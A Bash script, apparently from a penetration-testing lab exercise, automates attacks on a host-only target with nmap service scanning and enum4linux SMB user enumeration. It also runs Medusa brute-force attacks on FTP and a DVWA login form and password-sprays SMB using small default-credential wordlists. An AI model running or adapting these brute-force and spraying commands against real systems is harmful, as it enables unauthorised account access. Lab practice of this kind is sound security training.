#!/bin/bash
# Script educacional para automação dos testes de laboratório com Nmap, Enum4linux e Medusa
# Uso exclusivo em ambiente isolado (Host-Only)

ALVO="192.168.56.102"

echo "[*] 1. Mapeando portas e serviços no alvo $ALVO..."
nmap -sV -p 21,22,80,445,139 $ALVO

echo "[*] 2. Gerando wordlists..."
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

echo "[*] 3. Executando força bruta em FTP (6 threads)..."
medusa -h $ALVO -U users.txt -P pass.txt -M ftp -t 6

echo "[*] 4. Executando força bruta no formulário web DVWA (6 threads)..."
medusa -h $ALVO -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6

echo "[*] 5. Enumerando usuários SMB..."
enum4linux -a $ALVO | tee enum4_output.txt

echo "[*] 6. Executando Password Spraying em SMB..."
medusa -h $ALVO -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

echo "[+] Testes finalizados!"
